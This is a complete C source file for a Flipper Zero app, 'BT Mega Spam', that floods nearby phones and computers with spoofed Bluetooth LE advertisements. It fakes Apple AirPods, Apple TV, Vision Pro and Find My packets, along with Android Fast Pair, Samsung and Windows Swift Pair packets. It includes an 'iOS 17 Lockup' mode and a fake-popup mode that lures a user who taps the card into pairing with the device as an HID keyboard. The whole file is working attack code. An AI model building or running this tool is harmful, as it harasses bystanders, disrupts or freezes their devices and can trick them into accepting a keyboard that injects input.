/* BT Mega Spam - BLE spammer for Flipper Zero. Single-file build.
 *
 * USE_BT_SERVICE 0 -> extra_beacon + gui + notification only.
 * USE_BT_SERVICE 1 -> plus bt service for the PAIR modes.
 *
 * Nearby-action packets carry a trailing byte after the auth tag: 0x10 for the
 * TV/HomePod family, 0x00 for phone/watch. Without it iOS drops the packet.
 * PAIR / POPUP advertises from the public address (so a tap can actually land
 * on the connectable HID profile) and stops the beacon after 12 s.
 */

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_bt.h>
#include <furi_hal_power.h>
#include <furi_hal_random.h>
#include <extra_beacon.h>
#include <gui/gui.h>
#include <gui/elements.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <stdio.h>
#include <string.h>

#define USE_BT_SERVICE 1

#if USE_BT_SERVICE
#include <bt/bt_service/bt.h>
#endif

#define TAG "BtMegaSpam"
#define SPAM_MAX_PACKET 31
#define SPAM_MODE_COUNT 36
#define INTENSITY_COUNT 5
#define PAIR_HOLD_MS 700
#define NEARBY_HOLD_MS 900
#define POPUP_HOLD_MS 2000
#define POPUP_WINDOW_MS 12000
#define ADV_INTERVAL 20
#define POPUP_MODEL 0x0E

typedef enum {
    ModeKindPair,
    ModeKindNearby,
    ModeKindFastPair,
    ModeKindEasySetup,
    ModeKindSwiftPair,
    ModeKindFindMy,
    ModeKindNameFlood,
    ModeKindSink,
    ModeKindPairing,
    ModeKindPairPopup,
} ModeKind;

typedef struct {
    const char* name;
    ModeKind kind;
    uint8_t param;
    uint8_t trail; /* nearby: trailing byte, pair: prefix */
} SpamMode;

static const SpamMode modes[SPAM_MODE_COUNT] = {
    {"ALL / SINK",        ModeKindSink,      0x00, 0x00},
    {"PAIR / POPUP",      ModeKindPairPopup, 0x00, 0x00},
    {"PAIR / HID",        ModeKindPairing,   0x00, 0x00},
    {"AirPods Pro",       ModeKindPair,      0x0E, 0x07},
    {"AirPods Pro 2",     ModeKindPair,      0x14, 0x07},
    {"AirPods 3",         ModeKindPair,      0x13, 0x07},
    {"AirPods 2",         ModeKindPair,      0x0F, 0x07},
    {"AirPods 1",         ModeKindPair,      0x02, 0x07},
    {"AirPods Max",       ModeKindPair,      0x0A, 0x07},
    {"Powerbeats Pro",    ModeKindPair,      0x0B, 0x07},
    {"Powerbeats 3",      ModeKindPair,      0x03, 0x07},
    {"Beats Solo Pro",    ModeKindPair,      0x0C, 0x07},
    {"Beats Studio Buds", ModeKindPair,      0x11, 0x07},
    {"Beats Fit Pro",     ModeKindPair,      0x12, 0x07},
    {"Beats Flex",        ModeKindPair,      0x10, 0x07},
    {"Beats X",           ModeKindPair,      0x05, 0x07},
    {"Vision Pro A",      ModeKindNearby,    0x0E, 0x10},
    {"Vision Pro B",      ModeKindNearby,    0x0B, 0x10},
    {"New iPhone",        ModeKindNearby,    0x09, 0x00},
    {"Transfer Number",   ModeKindNearby,    0x02, 0x00},
    {"Apple TV",          ModeKindNearby,    0x27, 0x10},
    {"Apple TV Setup",    ModeKindNearby,    0x01, 0x10},
    {"Apple TV Pair",     ModeKindNearby,    0x06, 0x10},
    {"Apple TV New User", ModeKindNearby,    0x20, 0x10},
    {"Apple TV AppleID",  ModeKindNearby,    0x2B, 0x10},
    {"Apple TV Audio",    ModeKindNearby,    0x2F, 0x10},
    {"Apple TV Color",    ModeKindNearby,    0x31, 0x10},
    {"HomePod Setup",     ModeKindNearby,    0x0B, 0x10},
    {"Apple Watch",       ModeKindNearby,    0x0D, 0x00},
    {"iOS 17 Lockup",     ModeKindPair,      0x02, 0x01},
    {"Android FastPair",  ModeKindFastPair,  0x00, 0x00},
    {"Samsung Buds",      ModeKindEasySetup, 0x0E, 0x00},
    {"Samsung Watch",     ModeKindEasySetup, 0x0F, 0x00},
    {"Windows SwiftPair", ModeKindSwiftPair, 0x00, 0x00},
    {"Find My",           ModeKindFindMy,    0x10, 0x00},
    {"Name Flood",        ModeKindNameFlood, 0x00, 0x00},
};

static const char* flood_names[] = {
    "AirPods Pro", "Galaxy Buds", "Free WiFi", "Samsung TV", "JBL Flip 6",
    "Pixel Buds", "Tesla Model 3", "Mi Band 8", "Sony WH-1000XM5",
    "Xbox Controller", "Tile Mate", "SmartTag2",
};

static const char* intensity_labels[INTENSITY_COUNT] = {
    "SOFT", "NORMAL", "HARD", "TURBO", "INSANE"};
/* on-air window per packet; advertising runs at a fixed 20 ms interval,
 * so each window yields 20/15/10/6/3 events per channel */
static const uint16_t intensity_ms[INTENSITY_COUNT] = {400, 300, 200, 120, 60};

static const struct {
    const char* label;
    GapAdvPowerLevelInd level;
} powers[] = {
    {"MAX", GapAdvPowerLevel_6dBm},
    {"+4", GapAdvPowerLevel_4dBm},
    {"0", GapAdvPowerLevel_0dBm},
    {"-8", GapAdvPowerLevel_Neg8_85dBm},
    {"-20", GapAdvPowerLevel_Neg19_75dBm},
};
#define POWER_COUNT COUNT_OF(powers)

/* ---------- builders ---------- */

static uint8_t build_pair(uint8_t prefix, uint8_t model, uint8_t* out) {
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x0E, 0x20, 0x75, 0xAA,
        0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    static const uint8_t status[] = {0x55, 0x75, 0xAA};
    memcpy(out, base, sizeof(base));
    out[6] = prefix;
    out[7] = model;
    out[9] = status[furi_hal_random_get() % COUNT_OF(status)];
    return sizeof(base);
}

/* 16 ff 4c 00 | 04 04 2a 00 00 00 | 0f 05 c1 <action> 60 4c 95 | 00 00 <trail> */
static uint8_t build_nearby(uint8_t action, uint8_t trail, uint8_t* out) {
    static const uint8_t base[23] = {
        0x16, 0xFF, 0x4C, 0x00, 0x04, 0x04, 0x2A, 0x00, 0x00, 0x00, 0x0F,
        0x05, 0xC1, 0x09, 0x60, 0x4C, 0x95, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[13] = action;
    out[19] = trail;
    return sizeof(base);
}

static uint8_t build_fastpair(uint8_t* out) {
    uint8_t model[3];
    furi_hal_random_fill_buf(model, sizeof(model));
    const uint8_t pkt[12] = {
        0x03, 0x03, 0x2C, 0xFE, 0x06, 0x16, 0x2C, 0xFE,
        model[0], model[1], model[2], 0x00,
    };
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_easysetup(uint8_t role, uint8_t* out) {
    uint8_t pkt[28] = {
        0x1B, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00, 0x01, 0x01,
        0xFF, 0x00, 0x00, 0x43, 0x02, role,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    furi_hal_random_fill_buf(&pkt[16], 4);
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_swiftpair(uint8_t* out) {
    static const char* names[] = {"Flip", "AirPods", "MX Keys", "Xbox Pad"};
    const char* n = names[furi_hal_random_get() % COUNT_OF(names)];
    uint8_t nl = (uint8_t)strlen(n);
    uint8_t i = 0;
    out[i++] = 0x03;
    out[i++] = 0x03;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = (uint8_t)(nl + 5);
    out[i++] = 0x16;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = 0x01;
    out[i++] = 0x06;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

static uint8_t build_findmy(uint8_t status, uint8_t* out) {
    const uint8_t head[8] = {0x1E, 0xFF, 0x4C, 0x00, 0x12, 0x19, 0x10, status};
    memcpy(out, head, sizeof(head));
    furi_hal_random_fill_buf(&out[8], SPAM_MAX_PACKET - 8);
    return SPAM_MAX_PACKET;
}

static uint8_t build_nameflood(uint8_t* out) {
    const char* n = flood_names[furi_hal_random_get() % COUNT_OF(flood_names)];
    uint8_t nl = (uint8_t)strlen(n);
    if(nl > 26) nl = 26;
    uint8_t i = 0;
    out[i++] = 0x02;
    out[i++] = 0x01;
    out[i++] = 0x06;
    out[i++] = (uint8_t)(nl + 1);
    out[i++] = 0x09;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

static uint8_t payload_build(uint8_t mode_index, uint8_t* out) {
    if(mode_index >= SPAM_MODE_COUNT) mode_index = 0;
    const SpamMode* m = &modes[mode_index];

    switch(m->kind) {
    case ModeKindPair:
        return build_pair(m->trail ? m->trail : 0x07, m->param, out);
    case ModeKindNearby:
        return build_nearby(m->param, m->trail, out);
    case ModeKindFastPair:
        return build_fastpair(out);
    case ModeKindEasySetup:
        return build_easysetup(m->param, out);
    case ModeKindSwiftPair:
        return build_swiftpair(out);
    case ModeKindFindMy:
        return build_findmy(m->param, out);
    case ModeKindNameFlood:
        return build_nameflood(out);
    case ModeKindSink:
    default: {
        uint8_t pick = 1 + (uint8_t)(furi_hal_random_get() % (SPAM_MODE_COUNT - 1));
        return payload_build(pick, out);
    }
    }
}

static bool mode_is_apple(uint8_t mode_index) {
    ModeKind k = modes[mode_index].kind;
    return k == ModeKindPair || k == ModeKindNearby || k == ModeKindPairPopup;
}

static uint16_t mode_hold_ms(uint8_t mode_index) {
    switch(modes[mode_index].kind) {
    case ModeKindNearby:
        return NEARBY_HOLD_MS;
    case ModeKindPairPopup:
        return POPUP_HOLD_MS;
    default:
        return PAIR_HOLD_MS;
    }
}

static bool mode_is_pairing(uint8_t mode_index) {
    ModeKind k = modes[mode_index].kind;
    return k == ModeKindPairing || k == ModeKindPairPopup;
}

/* ---------- state ---------- */

typedef struct {
    Gui* gui;
    ViewPort* view_port;
    FuriTimer* anim_timer;
    FuriThread* thread;
    FuriMutex* mutex;
    NotificationApp* notification;
#if USE_BT_SERVICE
    Bt* bt;
#endif

    GapExtraBeaconConfig base_config;

    volatile bool running;
    volatile bool exiting;
    bool radio_ok;
    bool pairing;
    uint8_t mode;
    uint8_t intensity;
    uint8_t power;
    uint32_t sent;
    uint32_t start_tick;
    uint32_t popup_tick;
    uint8_t phase;
} SpamApp;

/* ---------- drawing ---------- */

static void draw_text_fit(
    Canvas* canvas,
    uint8_t x,
    uint8_t y,
    const char* str,
    uint8_t max_w,
    Font font) {
    if(!str) return;
    canvas_set_font(canvas, font);
    if(canvas_string_width(canvas, str) <= max_w) {
        canvas_draw_str(canvas, x, y, str);
        return;
    }
    char buf[20];
    size_t len = strlen(str);
    if(len > sizeof(buf) - 1) len = sizeof(buf) - 1;
    memcpy(buf, str, len);
    buf[len] = 0;
    while(len > 0 && canvas_string_width(canvas, buf) > max_w) {
        len--;
        buf[len] = 0;
    }
    canvas_draw_str(canvas, x, y, buf);
}

static void draw_bt_rune(Canvas* canvas, uint8_t cx, uint8_t cy) {
    canvas_draw_line(canvas, cx, cy - 7, cx, cy + 7);
    canvas_draw_line(canvas, cx, cy - 7, cx + 4, cy - 3);
    canvas_draw_line(canvas, cx + 4, cy - 3, cx - 4, cy + 3);
    canvas_draw_line(canvas, cx, cy + 7, cx + 4, cy + 3);
    canvas_draw_line(canvas, cx + 4, cy + 3, cx - 4, cy - 3);
}

static void draw_waves(Canvas* canvas, uint8_t cx, uint8_t cy, uint8_t phase) {
    for(uint8_t i = 0; i < 3; i++) {
        uint8_t r = 9 + ((phase + i * 5) % 15);
        canvas_draw_circle(canvas, cx, cy, r);
    }
}

static void draw_battery(Canvas* canvas, uint8_t pct) {
    canvas_draw_frame(canvas, 112, 2, 13, 8);
    canvas_draw_box(canvas, 125, 4, 2, 4);
    uint8_t fill = (uint8_t)((pct * 9) / 100);
    if(fill) canvas_draw_box(canvas, 113, 3, fill, 6);
}

static void draw_bars(Canvas* canvas, uint8_t x, uint8_t y, uint8_t level) {
    for(uint8_t i = 0; i < INTENSITY_COUNT; i++) {
        uint8_t h = 3 + i * 2;
        if(i < level + 1) {
            canvas_draw_box(canvas, x + i * 4, y - h, 3, h);
        } else {
            canvas_draw_frame(canvas, x + i * 4, y - h, 3, h);
        }
    }
}

static void draw_callback(Canvas* canvas, void* ctx) {
    SpamApp* app = ctx;
    furi_mutex_acquire(app->mutex, FuriWaitForever);

    bool running = app->running;
    bool radio_ok = app->radio_ok;
    bool pairing = app->pairing;
    uint8_t mode = app->mode;
    uint8_t intensity = app->intensity;
    uint8_t power = app->power;
    uint8_t phase = app->phase;
    uint32_t sent = app->sent;
    uint32_t start_tick = app->start_tick;
    uint32_t popup_tick = app->popup_tick;
    if(mode >= SPAM_MODE_COUNT) mode = 0;
    if(intensity >= INTENSITY_COUNT) intensity = 0;
    if(power >= POWER_COUNT) power = 0;

    bool popup = modes[mode].kind == ModeKindPairPopup;
    int32_t left_s = 0;
    if(popup && running && popup_tick) {
        uint32_t passed = (furi_get_tick() - popup_tick) / 1000;
        left_s = (int32_t)POPUP_WINDOW_MS / 1000 - (int32_t)passed;
        if(left_s < 0) left_s = 0;
    }

    canvas_set_color(canvas, ColorWhite);
    canvas_draw_box(canvas, 0, 0, 128, 64);

    canvas_set_color(canvas, ColorBlack);
    canvas_draw_box(canvas, 0, 0, 128, 12);
    canvas_set_color(canvas, ColorWhite);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 10, "BT MEGA SPAM");
    draw_battery(canvas, furi_hal_power_get_pct());
    canvas_set_color(canvas, ColorBlack);

    if(pairing) {
        canvas_draw_rframe(canvas, 4, 16, 120, 22, 3);
        canvas_set_font(canvas, FontPrimary);
        canvas_draw_str_aligned(
            canvas, 64, 28, AlignCenter, AlignCenter, running ? "PAIRABLE" : "PAIR MODE");
        canvas_set_font(canvas, FontSecondary);
        if(popup) {
            char hint[24];
            snprintf(hint, sizeof(hint), "tap card, %lds left", (long)left_s);
            canvas_draw_str_aligned(canvas, 64, 35, AlignCenter, AlignCenter, hint);
        } else {
            canvas_draw_str_aligned(
                canvas, 64, 35, AlignCenter, AlignCenter, "BT settings > Flipper Zero");
        }
        draw_text_fit(
            canvas,
            4,
            47,
            popup ? "then pair in BT settings" : "HID keyboard profile",
            120,
            FontSecondary);
    } else {
        if(running) draw_waves(canvas, 16, 26, phase);
        draw_bt_rune(canvas, 16, 26);
        if(running) {
            canvas_draw_disc(canvas, 16, 26, 2);
        } else {
            canvas_invert_color(canvas);
            canvas_draw_disc(canvas, 16, 26, 2);
            canvas_invert_color(canvas);
        }

        draw_text_fit(canvas, 32, 23, modes[mode].name, 78, FontPrimary);

        char idx[12];
        snprintf(idx, sizeof(idx), "%02u/%02u", mode + 1, SPAM_MODE_COUNT);
        canvas_set_font(canvas, FontSecondary);
        canvas_draw_str_aligned(canvas, 126, 33, AlignRight, AlignBottom, idx);

        draw_bars(canvas, 34, 35, intensity);
        draw_text_fit(canvas, 56, 33, intensity_labels[intensity], 36, FontSecondary);

        canvas_draw_line(canvas, 3, 38, 125, 38);

        char line[36];
        if(!radio_ok) {
            snprintf(line, sizeof(line), "BT OFF - enable in settings");
        } else {
            uint32_t pps = 0;
            if(running && start_tick) {
                uint32_t dt = (furi_get_tick() - start_tick) / 1000;
                if(dt > 0) pps = sent / dt;
            }
            snprintf(
                line, sizeof(line), "TX %s  %lup/s", powers[power].label, (unsigned long)pps);
        }
        draw_text_fit(canvas, 3, 47, line, 122, FontSecondary);
    }

    elements_button_left(canvas, "mode");
    elements_button_center(
        canvas, pairing ? (running ? "STOP" : "PAIR") : (running ? "STOP" : "START"));
    elements_button_right(canvas, "mode");

    furi_mutex_release(app->mutex);
}

/* ---------- radio ---------- */

static void make_random_address(uint8_t* addr) {
    furi_hal_random_fill_buf(addr, 6);
    addr[5] |= 0xC0;
}

static bool beacon_send(GapExtraBeaconConfig* cfg, const uint8_t* packet, uint8_t len) {
    if(furi_hal_bt_extra_beacon_is_active()) {
        furi_hal_bt_extra_beacon_stop();
    }
    if(!furi_hal_bt_extra_beacon_set_config(cfg)) {
        furi_hal_bt_extra_beacon_stop();
        furi_delay_ms(2);
        if(!furi_hal_bt_extra_beacon_set_config(cfg)) return false;
    }
    if(!furi_hal_bt_extra_beacon_set_data(packet, len)) return false;
    return furi_hal_bt_extra_beacon_start();
}

static int32_t spam_thread(void* ctx) {
    SpamApp* app = ctx;
    uint8_t packet[SPAM_MAX_PACKET];
    GapExtraBeaconConfig cfg = app->base_config;
    uint8_t len = 0;
    uint32_t rebuild_at = 0;
    bool built = false;
    uint32_t fails = 0;
    uint32_t popup_start = 0;
    bool popup_done = false;

    while(app->running) {
        uint8_t intensity = app->intensity;
        if(intensity >= INTENSITY_COUNT) intensity = 0;
        uint16_t window = intensity_ms[intensity];

        furi_mutex_acquire(app->mutex, FuriWaitForever);
        uint8_t mode = app->mode;
        uint8_t power = app->power;
        bool pairing = app->pairing;
        furi_mutex_release(app->mutex);
        if(mode >= SPAM_MODE_COUNT) mode = 0;
        if(power >= POWER_COUNT) power = 0;

        cfg.adv_power_level = powers[power].level;
        cfg.min_adv_interval_ms = ADV_INTERVAL;
        cfg.max_adv_interval_ms = ADV_INTERVAL;

        uint32_t now = furi_get_tick();

        if(pairing) {
            /* card phase: fixed public address so a tap can reach the profile,
             * then hand the radio over to the link after the window */
            if(popup_start == 0) popup_start = now;
            cfg.address_type = GapAddressTypePublic;
            if(!popup_done && (now - popup_start) > POPUP_WINDOW_MS) {
                popup_done = true;
                if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
                furi_thread_flags_wait(1, FuriFlagWaitAny, 200);
                continue;
            }
            if(!built) {
                len = build_pair(0x07, POPUP_MODEL, packet);
                built = true;
            }
        } else {
            cfg.address_type = GapAddressTypeRandom;
            bool apple = mode_is_apple(mode);
            if(!built || !apple || now >= rebuild_at) {
                make_random_address(cfg.address);
                len = payload_build(mode, packet);
                built = true;
                rebuild_at = now + mode_hold_ms(mode);
            }
        }

        if(beacon_send(&cfg, packet, len)) {
            fails = 0;
            furi_mutex_acquire(app->mutex, FuriWaitForever);
            app->sent++;
            furi_mutex_release(app->mutex);
        } else {
            fails++;
            if(fails > 20) {
                furi_delay_ms(50);
                fails = 0;
                built = false;
            }
        }

        furi_thread_flags_wait(1, FuriFlagWaitAny, window);
        furi_hal_bt_extra_beacon_stop();
    }

    return 0;
}

/* ---------- control ---------- */

static void start_spam(SpamApp* app) {
    if(app->running) return;
    if(!app->radio_ok) {
        notification_message(app->notification, &sequence_error);
        return;
    }

    app->sent = 0;
    app->start_tick = furi_get_tick();
    app->popup_tick = furi_get_tick();
    app->running = true;

    bool popup = modes[app->mode].kind == ModeKindPairPopup;

    if(mode_is_pairing(app->mode)) {
        if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
        app->pairing = true;
#if USE_BT_SERVICE
        bt_set_profile(app->bt, BtProfileHidKeyboard);
#endif
        if(popup) {
            app->thread = furi_thread_alloc_ex("BtMegaSpam", 3072, spam_thread, app);
            furi_thread_start(app->thread);
        }
    } else {
#if USE_BT_SERVICE
        if(app->pairing) {
            bt_set_profile(app->bt, BtProfileSerial);
            app->pairing = false;
        }
#endif
        app->thread = furi_thread_alloc_ex("BtMegaSpam", 3072, spam_thread, app);
        furi_thread_start(app->thread);
    }

    notification_message(app->notification, &sequence_display_backlight_enforce_on);
    notification_message(app->notification, &sequence_blink_start_cyan);
}

static void stop_spam(SpamApp* app) {
    if(!app->running) return;
    app->running = false;

    if(app->thread) {
        furi_thread_flags_set(furi_thread_get_id(app->thread), 1);
        furi_thread_join(app->thread);
        furi_thread_free(app->thread);
        app->thread = NULL;
    }
    if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();

#if USE_BT_SERVICE
    if(app->pairing) {
        app->pairing = false;
        bt_set_profile(app->bt, BtProfileSerial);
    }
#else
    app->pairing = false;
#endif

    notification_message(app->notification, &sequence_blink_stop);
    notification_message(app->notification, &sequence_display_backlight_enforce_auto);
}

static void restart_spam(SpamApp* app) {
    bool was_running = app->running;
    stop_spam(app);
    if(was_running) start_spam(app);
}

static void input_callback(InputEvent* event, void* ctx) {
    SpamApp* app = ctx;
    bool changed = true;
    bool need_restart = false;

    furi_mutex_acquire(app->mutex, FuriWaitForever);

    switch(event->type) {
    case InputTypeShort:
        switch(event->key) {
        case InputKeyOk:
            if(app->running) {
                furi_mutex_release(app->mutex);
                stop_spam(app);
                view_port_update(app->view_port);
                return;
            }
            start_spam(app);
            break;
        case InputKeyLeft:
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
            need_restart = true;
            break;
        case InputKeyRight:
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
            need_restart = true;
            break;
        case InputKeyUp:
            app->intensity = (app->intensity + 1) % INTENSITY_COUNT;
            need_restart = true;
            break;
        case InputKeyDown:
            app->intensity = (app->intensity + INTENSITY_COUNT - 1) % INTENSITY_COUNT;
            need_restart = true;
            break;
        case InputKeyBack:
            app->exiting = true;
            furi_mutex_release(app->mutex);
            return;
        default:
            changed = false;
            break;
        }
        break;

    case InputTypeLong:
        if(event->key == InputKeyUp) {
            app->power = (app->power + 1) % POWER_COUNT;
            need_restart = true;
        } else if(event->key == InputKeyDown) {
            app->power = (app->power + POWER_COUNT - 1) % POWER_COUNT;
            need_restart = true;
        } else {
            changed = false;
        }
        break;

    case InputTypeRepeat:
        if(event->key == InputKeyLeft) {
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
            need_restart = true;
        } else if(event->key == InputKeyRight) {
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
            need_restart = true;
        } else {
            changed = false;
        }
        break;

    default:
        changed = false;
        break;
    }

    need_restart = need_restart && app->running;
    furi_mutex_release(app->mutex);

    if(need_restart) restart_spam(app);
    if(changed) view_port_update(app->view_port);
}

static void anim_timer_callback(void* ctx) {
    SpamApp* app = ctx;
    app->phase = (app->phase + 1) % 60;
    view_port_update(app->view_port);
}

/* ---------- entry ---------- */

int32_t bt_mega_spam_app(void* p) {
    UNUSED(p);

    GapExtraBeaconConfig prev_cfg;
    const GapExtraBeaconConfig* prev_ptr = furi_hal_bt_extra_beacon_get_config();
    if(prev_ptr) memcpy(&prev_cfg, prev_ptr, sizeof(prev_cfg));
    uint8_t prev_data[EXTRA_BEACON_MAX_DATA_SIZE];
    uint8_t prev_len = furi_hal_bt_extra_beacon_get_data(prev_data);
    bool prev_active = furi_hal_bt_extra_beacon_is_active();
    if(prev_active) furi_hal_bt_extra_beacon_stop();

    SpamApp* app = malloc(sizeof(SpamApp));
    memset(app, 0, sizeof(SpamApp));
    app->mutex = furi_mutex_alloc(FuriMutexTypeNormal);

#if USE_BT_SERVICE
    app->bt = furi_record_open(RECORD_BT);
    furi_hal_bt_ensure_c2_mode(BleGlueC2ModeStack);
    app->radio_ok = furi_hal_bt_is_alive();
    if(app->radio_ok) bt_disconnect(app->bt);
#else
    app->radio_ok = furi_hal_bt_is_alive();
#endif

    app->base_config.adv_channel_map = GapAdvChannelMapAll;
    app->base_config.adv_power_level = GapAdvPowerLevel_6dBm;
    app->base_config.address_type = GapAddressTypeRandom;
    app->base_config.min_adv_interval_ms = ADV_INTERVAL;
    app->base_config.max_adv_interval_ms = ADV_INTERVAL;
    make_random_address(app->base_config.address);

    app->power = 0;
    app->intensity = 2;
    app->mode = 1;

    app->notification = furi_record_open(RECORD_NOTIFICATION);

    app->view_port = view_port_alloc();
    view_port_draw_callback_set(app->view_port, draw_callback, app);
    view_port_input_callback_set(app->view_port, input_callback, app);

    app->gui = furi_record_open(RECORD_GUI);
    gui_add_view_port(app->gui, app->view_port, GuiLayerFullscreen);

    app->anim_timer = furi_timer_alloc(anim_timer_callback, FuriTimerTypePeriodic, app);
    furi_timer_start(app->anim_timer, 100);

    while(!app->exiting) {
        furi_delay_ms(100);
    }

    furi_timer_stop(app->anim_timer);
    furi_timer_free(app->anim_timer);

    stop_spam(app);

    gui_remove_view_port(app->gui, app->view_port);
    view_port_free(app->view_port);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);

    if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
    if(prev_ptr) furi_hal_bt_extra_beacon_set_config(&prev_cfg);
    furi_hal_bt_extra_beacon_set_data(prev_data, prev_len);
    if(prev_active) furi_hal_bt_extra_beacon_start();

#if USE_BT_SERVICE
    furi_record_close(RECORD_BT);
#endif
    furi_mutex_free(app->mutex);
    free(app);
    return 0;
}
